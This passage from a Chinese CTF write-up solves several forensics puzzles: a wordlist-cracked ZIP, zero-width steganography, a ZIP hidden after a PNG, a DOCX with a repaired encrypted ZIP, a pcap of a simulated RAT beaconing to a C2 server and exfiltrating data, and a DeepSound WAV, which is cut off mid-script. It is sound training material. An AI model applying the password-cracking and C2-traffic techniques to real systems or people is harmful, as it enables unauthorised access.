Using file selfcheck.txt as only file to check
$ john --session=self --wordlist=/usr/share/wordlists/rockyou.txt --pot=self.pot self.john || true
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
silent           (silent-parser.zip/selfcheck.txt)
$ john --show --pot=self.pot self.john || true
silent-parser.zip/selfcheck.txt:silent:selfcheck.txt:silent-parser.zip::../silent-parser.zip

1 password hash cracked, 0 left
```

用 ​`unzip -o -P silent`​ 解包，原包 SHA-256 仍是 ​`8e3c...`​，解出两个文件。​`readme.txt`​ 是 ASCII，正文把判断条件写得很直白：​`selfcheck.txt was exported by an automated tool.`​、​`verify that your viewer preserved every character.`​、​`Rendering is not evidence.`。这说明渲染出来的结论不能直接用。

```shell
$ rm -rf silent-parser-extracted
$ mkdir silent-parser-extracted
$ unzip -o -P silent silent-parser.zip -d silent-parser-extracted
Archive:  silent-parser.zip
 extracting: silent-parser-extracted/selfcheck.txt  
 extracting: silent-parser-extracted/readme.txt  
$ sha256sum silent-parser.zip
8e3c64ce9f0bd35d5964f9de69ade8c8846e1d5ce1a9d24f0b2a22440a30d914  silent-parser.zip
$ find silent-parser-extracted -maxdepth 2 -type f -printf '%p %s bytes\n'
silent-parser-extracted/selfcheck.txt 835 bytes
silent-parser-extracted/readme.txt 171 bytes
$ file silent-parser-extracted/*
silent-parser-extracted/readme.txt:    ASCII text
silent-parser-extracted/selfcheck.txt: Unicode text, UTF-8 text
$ cat silent-parser-extracted/readme.txt
selfcheck.txt was exported by an automated tool.
If the verdict does not match expectations, verify that your
viewer preserved every character. Rendering is not evidence.
```

`selfcheck.txt`​ 的 ​`status  : ok`​ 后面是一长串看似空白的字符。​`xxd`​ 里这段全是 ​`e2 80 8b`​ 和 ​`e2 80 8c`​，也就是 U+200B 与 U+200C；同一文件的 ​`verdict`​ 行直接显示 ​`flag{1nvisible_1s_n0t_4b53nt}`​。两者放在一起看，​`verdict` 更像渲染时给人看的诱饵，真正要读的是零宽序列。

```shell
$ xxd -g1 silent-parser-extracted/selfcheck.txt | head -160
00000040: 73 74 61 74 75 73 20 20 3a 20 6f 6b e2 80 8b e2 80 8b e2 80 8c  s  : ok....
00000290: 76 69 65 77 0a 76 65 72 64 69 63 74 20 3a 20 66  view.verdict : f
000002a0: 6c 61 67 7b 31 6e 76 69 73 69 62 6c 65 5f 31 73  lag{1nvisible_1s
000002b0: 5f 6e 30 74 5f 34 62 35 33 6e 74 7d 0a 0a 6e 6f  _n0t_4b53nt}..no
```

逐字符统计得到 ​`184`​ 个零宽字符，其中 U+200B 有 ​`89`​ 个，U+200C 有 ​`95`​ 个。按 U+200B 为 ​`0`​、U+200C 为 ​`1`​ 拼成 ​`184`​ bit，每 ​`8`​ bit 转一个字符，结果正好是 ​`1nv1s1bl3_1s_n0t_4b53nt`​。这里长度能被 ​`8` 整除，且输出全是可打印字符，编码方式可以直接确定。

```shell
$ python3 - <<'PY'
from pathlib import Path
from collections import Counter
s=Path('silent-parser-extracted/selfcheck.txt').read_text(encoding='utf-8')
zw=[c for c in s if c in '\u200b\u200c']
print('zero-width count',len(zw))
print(Counter(hex(ord(c)) for c in zw))
bits=''.join('0' if c=='\u200b' else '1' for c in zw)
hidden=''.join(chr(int(bits[i:i+8],2)) for i in range(0,len(bits),8))
print(hidden)
PY
zero-width count 184
Counter({'0x200c': 95, '0x200b': 89})
1nv1s1bl3_1s_n0t_4b53nt
```

再做一次对照，渲染出的 ​`flag{1nvisible_1s_n0t_4b53nt}`​ 和零宽解码拼出的 ​`flag{1nv1s1bl3_1s_n0t_4b53nt}`​ 不相等，差异落在 ​`1nvisible`​ 与 ​`1nv1s1bl3`​。​`readme.txt`​ 已经说明 ​`Rendering is not evidence`，所以取零宽结果。

```shell
$ python3 - <<'PY'
import re
from pathlib import Path
s=Path('silent-parser-extracted/selfcheck.txt').read_text(encoding='utf-8')
visible=re.search(r'flag\{[^}]+\}',s).group(0)
bits=''.join('0' if c=='\u200b' else '1' for c in s if c in '\u200b\u200c')
hidden='flag{'+''.join(chr(int(bits[i:i+8],2)) for i in range(0,len(bits),8))+'}'
print('visible =',visible)
print('hidden  =',hidden)
print('equal   =',visible==hidden)
PY
visible = flag{1nvisible_1s_n0t_4b53nt}
hidden  = flag{1nv1s1bl3_1s_n0t_4b53nt}
equal   = False
```

最后用原始 ​`silent-parser.zip`​ 跑完整复现脚本，密码 ​`silent`​，只从压缩包读 ​`selfcheck.txt`​，断言零宽位数和最终字符串，成功时只打印 flag。解压出的 ​`selfcheck.txt`​ 和 ​`readme.txt` 也与包内字节一致，确认没有在解包或转码时改动原文件。

```python
import zipfile

with zipfile.ZipFile('silent-parser.zip') as z:
    z.setpassword(b'silent')
    data = z.read('selfcheck.txt').decode('utf-8')

bits = ''.join('0' if c == '\u200b' else '1' for c in data if c in '\u200b\u200c')
hidden = ''.join(chr(int(bits[i:i + 8], 2)) for i in range(0, len(bits), 8))
flag = 'flag{' + hidden + '}'
assert len(bits) == 184
assert flag == 'flag{1nv1s1bl3_1s_n0t_4b53nt}'
print(flag)
```

‍

```text
flag{1nv1s1bl3_1s_n0t_4b53nt}
```

flag{1nv1s1bl3_1s_n0t_4b53nt}

### 这张图有点重

解压 ​`zip`​ 后只有 ​`evidence.png`​ 和 ​`题面.md`​，​`evidence.png`​ 是 ​`5069752`​ 字节，图像尺寸却只有 ​`1600x900`。这个大小对一张深色截图来说过大，先判断文件尾部还有数据。

```shell
$ file heavy_extract/evidence.png
heavy_extract/evidence.png: PNG image data, 1600 x 900, 8-bit/color RGB, non-interlaced
$ python3 - <<'PY'
import struct
p=open('heavy_extract/evidence.png','rb').read()
i=8
while i<len(p)-8:
    ln=struct.unpack('>I',p[i:i+4])[0]
    typ=p[i+4:i+8].decode('latin1')
    if typ in ('iTXt','tEXt','IEND'):
        print(typ,'len',ln,'offset',i)
    i+=12+ln
    if typ=='IEND':
        print('trailing',len(p)-i,p[i:i+16].hex())
        break
PY
iTXt len 70 offset 33
tEXt len 24 offset 115
IEND len 0 offset 2138846
trailing 2930894 504b0304140000000800708e525ddfd8
```

IEND 后面有 ​`2930894`​ 字节，开头 ​`504b0304`​ 直接说明是 ZIP。把这段切出来，清单里是 ​`readme.txt`​ 和 ​`backup.gif`。

```shell
$ python3 - <<'PY'
p=open('heavy_extract/evidence.png','rb').read()
open('embedded_trailer.zip','wb').write(p[p.find(b'IEND')+8:])
PY
$ unzip -l embedded_trailer.zip
Archive:  embedded_trailer.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
    273  2026-10-18 17:51   readme.txt
2937746  2026-10-18 17:51   backup.gif
---------                   -------
2938019                    2 files
$ unzip embedded_trailer.zip -d embedded_extract
Archive:  embedded_trailer.zip
  inflating: embedded_extract/readme.txt
  inflating: embedded_extract/backup.gif
```

`backup.gif`​ 是 ​`640 x 360`​ 的 GIF89a。逐帧导出后扫二维码，只有 ​`gif_frames/frame18.png`​ 出码，内容是 ​`flag{h1dd3n_1n_7h3_`​，末尾没有 ​`}`，说明它只是 flag 的前半。

```shell
$ file embedded_extract/backup.gif
embedded_extract/backup.gif: GIF image data, version 89a, 640 x 360
$ mkdir -p gif_frames
$ python3 - <<'PY'
from PIL import Image, ImageSequence
im=Image.open('embedded_extract/backup.gif')
for idx,fr in enumerate(ImageSequence.Iterator(im),1):
    fr.convert('RGB').save(f'gif_frames/frame18.png' if idx==18 else f'gif_frames/frame{idx:02d}.png')
PY
$ for f in gif_frames/*.png; do zbarimg --raw "$f" 2>/dev/null && echo "$f"; done
flag{h1dd3n_1n_7h3_
gif_frames/frame18.png
```

`readme.txt`​ 也说明恢复校验值是占位符，并提示备份损坏时回到原始截图找完整记录。这个提示把方向指回 ​`evidence.png` 本身的元数据。

```shell
$ cat embedded_extract/readme.txt
backup_2024 - 自动备份
========================
本目录由 DESKTOP-7F3A 的备份任务生成。
恢复校验占位符（不是题目答案，平台校验会拒绝）：flag{dummy_backup_checksum}
如备份文件损坏，请先从原始截图中找回完整记录。
```

PNG 前面除了 ​`iTXt Comment`​，还有一个 ​`tEXt Description`​，值为 ​`==QfkFjcilHa`​。这串像是倒过来的 Base64，反转后解码得到 ​`hybr1d}`，正好补上二维码缺失的后半。

```shell
$ python3 - <<'PY'
from pathlib import Path
p=Path('heavy_extract/evidence.png').read_bytes()
for off,ln in [(33,70),(115,24)]:
    print(repr(p[off+8:off+8+ln]))
PY
b'Comment\x00\x00\x00\x00\x00DESKTOP-7F3A / 2024-11-03 21:47:12 / \xe6\x88\xaa\xe5\x9b\xbe\xe5\xaf\xbc\xe5\x87\xba\xe6\x9c\xaa\xe5\x8e\x8b\xe7\xbc\xa9'
b'Description\x00==QfkFjcilHa'
$ python3 -c "import base64; print(base64.b64decode('==QfkFjcilHa'[::-1]).decode())"
hybr1d}
```

把外层 ZIP、IEND 后的内层 ZIP、GIF 异常帧二维码和 PNG 元数据串起来，可以直接从题目压缩包算出 flag。

```python
import base64
import io
import struct
import sys
import zipfile

import cv2
import numpy as np
from PIL import Image, ImageSequence

outer = zipfile.ZipFile(sys.argv[1])
png_name = next(name for name in outer.namelist() if name.lower().endswith(".png"))
png = outer.read(png_name)

inner = zipfile.ZipFile(io.BytesIO(png[png.find(b"IEND") + 8:]))
gif = Image.open(io.BytesIO(inner.read("backup.gif")))
frames = [np.array(frame.convert("RGB"))[:, :, ::-1] for frame in ImageSequence.Iterator(gif)]
prefix, _, _ = cv2.QRCodeDetector().detectAndDecode(frames[17])

offset = 8
suffix = ""
while offset + 12 <= len(png):
    length = struct.unpack(">I", png[offset:offset + 4])[0]
    ctype = png[offset + 4:offset + 8]
    if ctype == b"tEXt":
        key, value = png[offset + 8:offset + 8 + length].split(b"\x00", 1)
        if key == b"Description":
            suffix = base64.b64decode(value[::-1]).decode()
            break
    if ctype == b"IEND":
        break
    offset += 12 + length

print(prefix + suffix)
```

```shell
$ python3 solve.py heavy_image_zip
flag{h1dd3n_1n_7h3_hybr1d}
```

flag{h1dd3n_1n_7h3_hybr1d}

### 考试承诺书

`zip`​ 是个 35551 字节的文件，没有扩展名。读前 32 字节看到 ​`50 4B 03 04 14 00 00 00 08 00 C4 92 53 5D D4 E0 82 85 70 87 00 00 5A 91 00 00 0F 00 1D 00 BF BC`​，​`PK\x03\x04`​ 说明这是 ZIP，​`08 00`​ 是 deflate。SHA256 记作 ​`57F46BF69AC8D608BCDBB545741147714BF39AEA5B00ADE98EF3F6FCBAADA9B4`，后面只对副本动手。

```shell
$ Get-ChildItem -Force 'MISC/考试承诺书/zip' | Select-Object Name,Length,Mode,FullName | Format-Table -AutoSize
Name   Length Mode  FullName
----   ------ ----  --------
zip     35551 -a--- H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\考试承诺书\zip
$ $b=[System.IO.File]::ReadAllBytes('MISC/考试承诺书/zip'); ($b[0..31] | ForEach-Object { $_.ToString('X2') }) -join ' '
50 4B 03 04 14 00 00 00 08 00 C4 92 53 5D D4 E0 82 85 70 87 00 00 5A 91 00 00 0F 00 1D 00 BF BC
$ (Get-FileHash 'MISC/考试承诺书/zip' -Algorithm SHA256).Hash
57F46BF69AC8D608BCDBB545741147714BF39AEA5B00ADE98EF3F6FCBAADA9B4
```

传到 ​`workspace:/challenge.zip`​ 的任务回到 ​`paused`​，报错原文 ​`destination conflict: choose a different target name; existing data was not overwritten`​，那个位置原有一个 858 字节的旧文件。改传 ​`workspace:/exam_zip_challenge.zip`​ 后任务回到 ​`completed`​，​`size`​ 是 35551，​`sha256`​ 是 ​`57f46bf69ac8d608bcdbb545741147714bf39aea5b00ade98ef3f6fcbaada9b4`，和原件对上。

列目录看到两个成员，​`考试承诺书.docx`​ 37210 字节、​`题面.txt`​ 747 字节。​`zipinfo -v`​ 里两项都写着 ​`file security status: not encrypted`​ 和 ​`compression method: deflated`，外层没有密码，直接解包就能看内容。

```shell
$ 7z l exam_zip_challenge.zip
   Date      Time    Attr         Size   Compressed  Name
2026-10-19 18:22:06 ....A        37210        34672  考试承诺书.docx
2026-10-18 21:03:14 ....A          747          491  题面.txt
$ zipinfo -v exam_zip_challenge.zip 2>&1 | head -200
  考试承诺书.docx
  compression method:                             deflated
  file security status:                           not encrypted
```

解包后 ​`题面.txt` 里留下两行指向性文字。它们把判断压到两个方向：文档里有看不见的内容，以及某个照片文件另有文章。

```shell
$ 7z x -y -oexam_extract exam_zip_challenge.zip >/dev/null 2>&1
$ cat 'exam_extract/题面.txt'
1. 有些东西"看"不见，不代表不存在。
2. 有的照片，不一定是照片。
```

把 DOCX 再解一层，​`find`​ 加 ​`file`​ 的结果里 ​`word/media/cctv.jpg`​ 只有 240 字节，被识别成 ​`Zip archive data`​，还带 ​`method=AES Encrypted`。名字叫 jpg，内容却是加密 ZIP，这和第二条提示对上了。

```shell
$ 7z x -y -odocx_x 'exam_extract/考试承诺书.docx' >/dev/null 2>&1
$ find docx_x -type f -exec file {} \;
docx_x/word/document.xml: XML 1.0 document, Unicode text, UTF-8 text, with very long lines (1919)
docx_x/word/media/cctv.jpg: Zip archive data, made by v2.0, extract using at least v2.0, last modified, last modified Sun, Oct 19 2026 18:22:06, uncompressed size 71, method=AES Encrypted
```

`document.xml`​ 里有一段被设成白色和极小字号的文字，正文里看不见。取出来的字符串是 ​`密码：buguake`，这就是内层 ZIP 的口令。

```text
<w:r><w:rPr><w:color w:val="FFFFFF"/><w:sz w:val="2"/></w:rPr><w:t>密码：buguake</w:t></w:r>
```

直接拿 7-Zip 列 ​`cctv.jpg`​ 失败，回 ​`Cannot open the file as archive`​。​`xxd`​ 显示开头 4 字节是 ​`00000000`​，正常 ZIP 应该是 ​`50 4B 03 04`​，文件头被改掉了。​`zipinfo`​ 又给出 ​`compression method: unknown (99)`​、​`file security status: encrypted`​、压缩长度 104、原始长度 71，扩展字段 ​`0x9901`​ 的数据 ​`02 00 41 45 03 08 00` 指向 AES v2、AES-256、deflate。

```shell
$ 7z l -slt docx_x/word/media/cctv.jpg 2>&1
ERROR: docx_x/word/media/cctv.jpg : Cannot open the file as archive
$ xxd docx_x/word/media/cctv.jpg
00000000: 0000 0000 1400 0100 6300 c392 535d 0000  ........c...S]..
00000010: 0000 6800 0000 4700 0000 0800 0b00 666c  ..h...G.......fl
$ zipinfo -v docx_x/word/media/cctv.jpg 2>&1 | head -80
  compression method:                             unknown (99)
  file security status:                           encrypted
  compressed size:                                104 bytes
  uncompressed size:                              71 bytes
  - A subfield with ID 0x9901 (unknown) and 7 data bytes:
    02 00 41 45 03 08 00.
```

`pyzipper`​ 按原文件读 ​`flag.txt`​ 报 ​`BadZipFile("Bad magic number for file header")`​，和损坏的文件头一致。把前 4 字节写回 ​`PK\x03\x04`​ 存成 ​`repaired_flag.zip`​，再用 ​`buguake`​ 解密，​`flag.txt` 出来 71 字节。

```shell
$ python3 -c "
data = bytearray(open('docx_x/word/media/cctv.jpg','rb').read())
print('original first 4:', data[:4].hex())
data[0:4] = b'PK\x03\x04'
open('repaired_flag.zip','wb').write(data)
print('repaired first 4:', data[:4].hex())
"
original first 4: 00000000
repaired first 4: 504b0304
$ python3 -c "
import pyzipper
with pyzipper.AESZipFile('repaired_flag.zip') as z:
    z.setpassword(b'buguake')
    for name in z.namelist():
        data = z.read(name)
        print('FILE:', name, 'LEN:', len(data))
        print(data.decode('utf-8', errors='replace'))
"
FILE: flag.txt LEN: 71
期末不挂科

flag = flag{上面那句话的 MD5（32 位小写）}
```

文件内容给出明文 ​`期末不挂科`​，要求取它的 32 位小写 MD5。​`md5sum`​ 和 ​`openssl md5`​ 算出的值一致，都是 ​`dde2c8acb3aab359a1c6424d326c4c26`。

```shell
$ printf '期末不挂科' | md5sum
dde2c8acb3aab359a1c6424d326c4c26  -
$ printf '期末不挂科' | openssl md5
MD5(stdin)= dde2c8acb3aab359a1c6424d326c4c26
```

从原始 ​`zip`​ 到 flag 的完整复现脚本如下，只用 ​`zipfile`​、​`pyzipper`​、​`hashlib`。

```python
import hashlib
import io
import re
import zipfile

import pyzipper

with zipfile.ZipFile('zip') as outer:
    docx = zipfile.ZipFile(io.BytesIO(outer.read('考试承诺书.docx')))
    xml = docx.read('word/document.xml').decode('utf-8')
    hidden = re.search(r'w:color w:val="FFFFFF"[^>]*>.*?<w:t>([^<]+)</w:t>', xml, re.S).group(1)
    password = hidden.split('：', 1)[1].encode('utf-8')
    fake_jpg = docx.read('word/media/cctv.jpg')

data = bytearray(fake_jpg)
assert bytes(data[:4]) == b'\x00\x00\x00\x00'
data[:4] = b'PK\x03\x04'

with pyzipper.AESZipFile(io.BytesIO(bytes(data))) as inner:
    inner.setpassword(password)
    note = inner.read('flag.txt').decode('utf-8')

target = note.splitlines()[0]
print('flag{' + hashlib.md5(target.encode('utf-8')).hexdigest() + '}')
```

flag{dde2c8acb3aab359a1c6424d326c4c26}

### 一道简单的威胁情报题

解压 ​`zip`​ 后，目录里只有 ​`traffic.pcap`​ 和 ​`题目.txt`​，没有可执行文件，能分析的只有抓包。​`file`​ 显示包是 ​`Zip archive data, at least v2.0 to extract, compression method=store`，所以直接看里面的 pcap。

```shell
$ file zip
zip: Zip archive data, at least v2.0 to extract, compression method=store
$ ls -la
-rw-rw-rw- 1 root root  278 11月25日 20:18 题目.txt
-rw-rw-rw- 1 root root 3145 10月15日 21:09 traffic.pcap
```

用 tshark 顺着 TCP 流看，​`tcp.stream eq 0` 是唯一一条会话。里面正好两组完整的 HTTP 请求响应，心跳和数据回传都在同一条流里，不需要再找别的端口。

```shell
$ tshark -r traffic.pcap -q -z follow,tcp,ascii,0
===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 0
Node 0: 10.10.20.15:49812
Node 1: 45.77.33.201:80
198
GET /gate.php?id=V0lOLTlGMkszTF9BZG1pbmlzdHJhdG9y HTTP/1.1
Host: cdn-update.xyz
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; evilRAT/2.1)
Accept: */*
Connection: keep-alive

	168
HTTP/1.1 200 OK
Date: Tue, 13 Oct 2026 19:12:06 GMT
Server: nginx/1.18.0
Content-Type: text/html; charset=utf-8
Content-Length: 7
Connection: keep-alive

idle-ok
96
POST /upload.php HTTP/1.1
Host: cdn-update.xyz
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; 
165
Windows NT 5.1; evilRAT/2.1)
Content-Type: application/x-www-form-urlencoded
Content-Length: 45
Connection: close

data=ZmxhZ3tjMl9leGYxbF92MWFfaHR0cF9iNHNlNjR9
	164
HTTP/1.1 200 OK
Date: Tue, 13 Oct 2026 19:12:08 GMT
Server: nginx/1.18.0
Content-Type: text/html; charset=utf-8
Content-Length: 8
Connection: close

received
===================================================================
```

节点行把两端写得很清楚，本地是 ​`10.10.20.15:49812`​，对端是 ​`45.77.33.201:80`​。两个请求的 ​`Host`​ 都填 ​`cdn-update.xyz`，但三层目的地址就是那个 IP，域名只是包在外面的解析层。用字段视图交叉核对外部目的地址，整个 pcap 里也只有它。

```shell
$ tshark -r traffic.pcap -T fields -e frame.number -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport -e http.request.uri -e http.server -e http.file_data
7	10.10.20.15	45.77.33.201	49812	80
10	10.10.20.15	45.77.33.201	49812	80	/gate.php?id=V0lOLTlGMkszTF9BZG1pbmlzdHJhdG9y
12	45.77.33.201	10.10.20.15	80	49812	/gate.php?id=V0lOLTlGMkszTF9BZG1pbmlzdHJhdG9y	nginx/1.18.0	69646c652d6f6b
19	10.10.20.15	45.77.33.201	49812	80	/upload.php	646174613d5a6d78685a33746a4d6c396c65475978624639324d57466661485230634639694e484e6c4e6a5239
21	45.77.33.201	10.10.20.15	80	49812	/upload.php	nginx/1.18.0	7265636569766564
```

第一条是 ​`GET /gate.php`​，回 ​`200 OK`​，响应体 ​`idle-ok`​，对应上线心跳。第二条是 ​`POST /upload.php`​，回 ​`200 OK`​，响应体 ​`received`​，对应数据回传。两条响应头都带 ​`Server: nginx/1.18.0`​。整包里可疑的编码串只有两处，分别在 ​`id` 参数和请求体里，都是 base64，直接解码。

```shell
$ echo V0lOLTlGMkszTF9BZG1pbmlzdHJhdG9y | base64 -d
WIN-9F2K3L_Administrator
$ echo ZmxhZ3tjMl9leGYxbF92MWFfaHR0cF9iNHNlNjR9 | base64 -d
flag{c2_exf1l_v1a_http_b4se64}
```

#### 木马连接的 C2 服务器 IP 地址是？

这一问要从抓包里找出木马回连的控制端地址。​`follow,tcp,ascii,0`​ 的节点行给出 ​`Node 1: 45.77.33.201:80`​，字段视图里帧 ​`7`​、​`10`​、​`19`​ 的 ​`ip.dst`​ 也全是这个值，没有第二个外部目的地址。​`Host: cdn-update.xyz`​ 只是域名，真正的连接落在 ​`45.77.33.201`​ 的 ​`80`​ 端口。按平台要求把地址包进 ​`flag{}` 提交。

flag{45.77.33.201}

#### 被控主机名及当前登录用户是？

这一问要求从上线流量里还原受害机的计算机名和当前登录账户。心跳请求 ​`GET /gate.php?id=V0lOLTlGMkszTF9BZG1pbmlzdHJhdG9y`​ 的 ​`id`​ 参数是 base64，解出来是 ​`WIN-9F2K3L_Administrator`​。​`WIN-9F2K3L`​ 是主机名，​`Administrator` 是当前登录用户，木马用下划线把两者拼成一个字段回传。

flag{WIN-9F2K3L_Administrator}

#### 该木马的名称及版本号是？

这一问要识别样本的名称和版本。包里没有可执行文件，标识只能从协议字段找。​`User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; evilRAT/2.1)`​ 前半段是伪装成 IE6 的常规字符串，末尾的 ​`evilRAT/2.1` 才是木马自己填的名字和版本。GET 与 POST 两个请求头里的值完全一致，不是单条报文的偶然内容。

flag{evilRAT/2.1}

#### 木马外传的数据内容是？

这一问要还原木马通过 HTTP 发出去的数据。​`POST /upload.php`​ 的请求体是 ​`data=ZmxhZ3tjMl9leGYxbF92MWFfaHR0cF9iNHNlNjR9`​，​`Content-Length: 45`​ 正好等于 ​`data=`​ 的 5 字节加上 40 字节 base64。解码得到 ​`flag{c2_exf1l_v1a_http_b4se64}`​，服务端回 ​`200 OK`​ 和 ​`received`，说明这次回传被完整接收。

flag{c2_exf1l_v1a_http_b4se64}

#### C2 服务器使用的 Web 服务软件及版本号是？

这一问要判断控制端跑的 Web 程序和版本。两条 ​`HTTP/1.1 200 OK`​ 响应头都写着 ​`Server: nginx/1.18.0`​。心跳的 ​`idle-ok`​ 和回传的 ​`received` 内容不同，但头里的值一样，排除了单条响应被改写的可能。

flag{nginx/1.18.0}

### music

`7z l -slt music.zip`​ 看到包里是 ​`music/prompt.txt`​ 和 ​`music/sound.wav`​，两个条目都是 ​`Encrypted = +`​，加密方式是 ​`AES-256 Deflate`​。ZIP 注释长度是 ​`14`​ 字节，原始字节按 ​`GBK` 解码是“密码是纯英文哦”。

```shell
$ 7z l -slt music.zip
Path = music/prompt.txt
Size = 33
Encrypted = +
Method = AES-256 Deflate
Path = music/sound.wav
Size = 1823640
Encrypted = +
Method = AES-256 Deflate
$ python3 - <<'EOF'
d=open('music.zip','rb').read()
i=d.rfind(b'PK\x05\x06')
print('eocd',i,'commentlen',int.from_bytes(d[i+20:i+22],'little'))
print(d[i+22:])
EOF
eocd 932433 commentlen 14
b'\xc3\xdc\xc2\xeb\xca\xc7\xb4\xbf\xd3\xa2\xce\xc4\xc5\xb6'
```

注释把口令范围压到纯英文，口令试到 ​`zxcv`​ 时两个加密条目都能解出。解包后 ​`prompt.txt`​ 只有一句提示，​`sound.wav`​ 是单声道 16 位 PCM，采样率 ​`44100 Hz`，这说明下一步要看采样数据本身。

```shell
$ 7z x -y -pzxcv music.zip -o/tmp/unpacked >/dev/null && echo ok
ok
$ file /tmp/unpacked/music/sound.wav
/tmp/unpacked/music/sound.wav: RIFF (little-endian) data, WAVE audio, Microsoft PCM, 16 bit, mono 44100 Hz
$ cat /tmp/unpacked/music/prompt.txt
音频密码也是纯英文哦。
```

先按 16 位有符号采样读一遍，低 4 位里只有很少采样非 0。索引 ​`244`​ 之后所有采样的低半字节全是 ​`0`，这说明隐藏数据集中放在音频开头的低半字节里，而不是追加在文件尾部。

```shell
$ python3 - <<'EOF'
import wave, collections
w=wave.open('/tmp/unpacked/music/sound.wav','rb'); d=w.readframes(w.getnframes())
s=[int.from_bytes(d[i:i+2],'little') for i in range(0,len(d),2)]
print('samples',len(s),'rate',w.getframerate(),'width',w.getsampwidth())
print('first8',s[:8])
for k in [0,1,2,3]:
 print('bit',k,'ones',sum((v>>k)&1 for v in s))
for start in [0,243,244,245]:
 print('from',start,'nibble counter',collections.Counter(v&15 for v in s[start:]).most_common(4))
EOF
samples 911757 rate 44100 width 2
first8 [68, 100, 165, 115, 36, 131, 276, 246]
bit 0 ones 117
bit 1 ones 119
bit 2 ones 131
bit 3 ones 124
from 0 nibble counter [(0, 911528), (14, 20), (12, 19), (4, 17)]
from 243 nibble counter [(0, 911513), (9, 1)]
from 244 nibble counter [(0, 911513)]
from 245 nibble counter [(0, 911512)]
```

按相邻两个采样的低半字节拼成一个字节，开头直接出现 ​`DSCF`​。字节 ​`04`​ 是 NormalQuality，​`01`​ 是加密标志，后面 ​`20`​ 字节是 ​`47a8416ec1820af1c8a75771d02b1cf8ccd174f3`。

```shell
$ python3 - <<'EOF'
import wave
w=wave.open('/tmp/unpacked/music/sound.wav','rb'); d=w.readframes(w.getnframes())
s=[int.from_bytes(d[i:i+2],'little') for i in range(0,len(d),2)]
b=bytes(((s[2*k]&15)<<4)|(s[2*k+1]&15) for k in range(len(s)//2))
print('head',b[:26].hex())
EOF
head 44534346040147a8416ec1820af1c8a75771d02b1cf8ccd174f3
```

`DSCF`​ 指向 DeepSound 容器。克隆源码后用 ​`ilspycmd`​ 反编译 ​`Steganography.dll`​，字段和解密流程就对上了：密钥是密码 ASCII 补零到 ​`32`​ 字节，头部 ​`6..26` 是这个密钥的 SHA1，密码取自提示里的纯英文。

```shell
$ git clone https://github.com/oneplus-x/DeepSound-2.0.git /tmp/deepsound_src
$ ilspycmd /tmp/deepsound_src/Steganography.dll > /tmp/steg_decomp.cs
$ grep -n 'DSCF\|SHA1\|Rijndael\|DecodeData' /tmp/steg_decomp.cs | head -12
485:  public const int AesBlockSize = 16;
487:  public const int HashSHA1Size = 20;
495:  private Rijndael aes;
567:  Array.Copy(encoding.GetBytes(value), array, encoding.GetBytes(value).Length);
568:  hash = SHA1.Create().ComputeHash(array);
660:  aes = Rijndael.Create();
661:  aes.Mode = CipherMode.ECB;
880:  if (!(@string != "DSCF"))
913:  if (@string != "DSCF")
939:  byte[] array4 = SHA1.Create().ComputeHash(aes.Key);
964:  if (string2.Remove(4) == "DSSF")
```

反编译代码里，​`Key`​ 的 setter 把密码复制进 ​`32`​ 字节数组，剩余位置保持 ​`0`​，然后把这个数组同时作为 AES 密钥和 SHA1 输入。加密模式写死为 ECB，​`PaddingMode.None`，所以解密时不需要处理填充。

```c
public string Key
{
    set
    {
        byte[] array = new byte[32];
        Array.Copy(encoding.GetBytes(value), array, encoding.GetBytes(value).Length);
        hash = SHA1.Create().ComputeHash(array);
        aes.Key = array;
    }
}

aes = Rijndael.Create();
aes.Mode = CipherMode.ECB;
aes.BlockSize = 128;
aes.Padding = PaddingMode.None;
```

`DecodeData`​ 的 NormalQuality 分支解释了前面的采样现象。它从 ​`baseData[num3]`​ 取高半字节，从 ​`baseData[num3 + 2]`​ 取低半字节；​`baseData` 是 WAV 的字节流，在 16-bit mono 里正好对应相邻两个采样的低半字节。

```c
case EncodeModes.NormalQuality:
{
    for (int k = 0; k < num; k++)
    {
        int num3 = k * 4;
        array[k] = (byte)((baseData[num3] & 0xF) << 4);
        array[k] = (byte)(array[k] | (baseData[num3 + 2] & 0xFu));
    }
    break;
}
```

头部解析也确认了 ​`6..26`​ 的用途。程序先要求开头是 ​`DSCF`​，再取 ​`20`​ 字节作为 ​`hash`，如果当前密钥的 SHA1 不等于它，就继续要密码。

```c
byte[] array2 = DecodeData(array, 104);
string @string = encoding.GetString(array2, 0, 4);
if (@string != "DSCF")
{
    return;
}
byte[] array3 = new byte[20];
Array.Copy(array2, 6, array3, 0, 20);
Encrypt = true;
if (hash == null || !ArrayTools.CompareArrays(array3, hash))
{
    Key = keyRequiredEventArgs.Key;
    byte[] array4 = SHA1.Create().ComputeHash(aes.Key);
    if (!ArrayTools.CompareArrays(array4, array3))
    {
        throw new Exception(Resources.T019);
    }
}
```

音频密码同样按纯英文试，​`zxcv`​ 的 ​`32` 字节零填充密钥 SHA1 与头部 20 字节完全一致，口令就此确定。

```shell
$ python3 - <<'EOF'
import wave,hashlib
w=wave.open('/tmp/unpacked/music/sound.wav','rb'); d=w.readframes(w.getnframes())
s=[int.from_bytes(d[i:i+2],'little') for i in range(0,len(d),2)]
b=bytes(((s[2*k]&15)<<4)|(s[2*k+1]&15) for k in range(len(s)//2))
dscf=b[:122]
key=b'zxcv'.ljust(32,b'\0')
print('hash',hashlib.sha1(key).hexdigest(),dscf[6:26].hex())
EOF
hash 47a8416ec1820af1c8a75771d02b1cf8ccd174f3 47a8416ec1820af1c8a75771d02b1cf8ccd174f3
```

`DSCF`​ 头后的 ​`96`​ 字节用这个密钥按 AES-256-ECB 解密，得到 ​`DSSFflag.txt`​。​`24..28`​ 是文件大小 ​`0x30`​，也就是 ​`48` 字节；文件内容提示取“我爱听音乐”的 MD5 小写。

```shell
$ python3 - <<'EOF'
import wave,hashlib,re
from Crypto.Cipher import AES
w=wave.open('/tmp/unpacked/music/sound.wav','rb'); d=w.readframes(w.getnframes())
s=[int.from_bytes(d[i:i+2],'little') for i in range(0,len(d),2)]
b=bytes(((s[2*k]&15)<<4)|(s[2*k+1]&15) for k in range(len(s)//2))
key=b'zxcv'.ljust(32,b'\0')
p=AES.new(key,AES.MODE_ECB).decrypt(b[:122][26:])
